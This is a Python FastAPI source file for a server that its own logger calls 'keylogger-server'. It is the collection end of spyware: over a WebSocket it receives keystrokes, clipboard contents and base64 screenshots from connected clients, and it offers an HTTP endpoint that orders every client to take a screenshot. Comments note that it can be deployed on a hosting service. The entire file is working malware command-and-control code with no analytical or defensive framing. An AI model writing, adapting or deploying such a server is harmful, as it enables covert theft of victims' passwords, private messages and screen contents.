from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from typing import List
import uvicorn
import logging
import base64
import os
import json
from datetime import datetime

# Setup logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("keylogger-server")

app = FastAPI()

# Connection Management (The Registry)
class ConnectionManager:
    def __init__(self):
        self.active_connections: List[WebSocket] = []

    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.active_connections.append(websocket)
        logger.info(f"Client connected. Total active connections: {len(self.active_connections)}")

    def disconnect(self, websocket: WebSocket):
        if websocket in self.active_connections:
            self.active_connections.remove(websocket)
            logger.info(f"Client disconnected. Total active connections: {len(self.active_connections)}")

    async def broadcast(self, message: dict):
        for connection in self.active_connections:
            try:
                await connection.send_json(message)
            except Exception as e:
                logger.error(f"Error sending message to a client: {e}")

manager = ConnectionManager()

@app.get("/trigger-screenshot")
async def trigger_screenshot():
    """
    HTTP endpoint to trigger a screenshot on all connected clients.
    """
    if not manager.active_connections:
        return {"status": "error", "message": "No clients connected"}
    
    await manager.broadcast({"command": "take_screenshot"})
    logger.info(f"Screenshot signal sent to {len(manager.active_connections)} clients")
    return {"status": "success", "message": "Screenshot signal sent to all clients"}

@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    await manager.connect(websocket)
    client_address = "Unknown" # FastAPI WebSocket doesn't provide remote_address easily
    try:
        while True:
            # Wait for messages from the client
            data = await websocket.receive_json()
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            
            msg_type = data.get("type", "unknown")
            content = data.get("data", "")
            
            if msg_type == "screenshot":
                image_b64 = content
                filename = f"screenshot_{int(datetime.now().timestamp())}.png"
                with open(filename, "wb") as f:
                    f.write(base64.b64decode(image_b64))
                logger.info(f"[{timestamp}] [SCREENSHOT] Saved as {filename}")
                await websocket.send_json({"status": "ACK", "type": "screenshot"})
            
            elif msg_type == "keystrokes":
                logger.info(f"[{timestamp}] [KEYS] {client_address}: {content}")
                await websocket.send_json({"status": "ACK", "type": "keystrokes"})
                
            elif msg_type == "clipboard":
                logger.info(f"[{timestamp}] [CLIP] {client_address}: {content}")
                await websocket.send_json({"status": "ACK", "type": "clipboard"})
                
            else:
                logger.info(f"[{timestamp}] [DATA] {client_address}: {content}")
                await websocket.send_json({"status": "ACK", "type": "data"})
                
    except WebSocketDisconnect:
        manager.disconnect(websocket)
    except Exception as e:
        logger.error(f"WebSocket error: {e}")
        manager.disconnect(websocket)

if __name__ == "__main__":
    # Render.com usually provides a PORT environment variable
    port = int(os.environ.get("PORT", 8765))
    uvicorn.run(app, host="0.0.0.0", port=port)
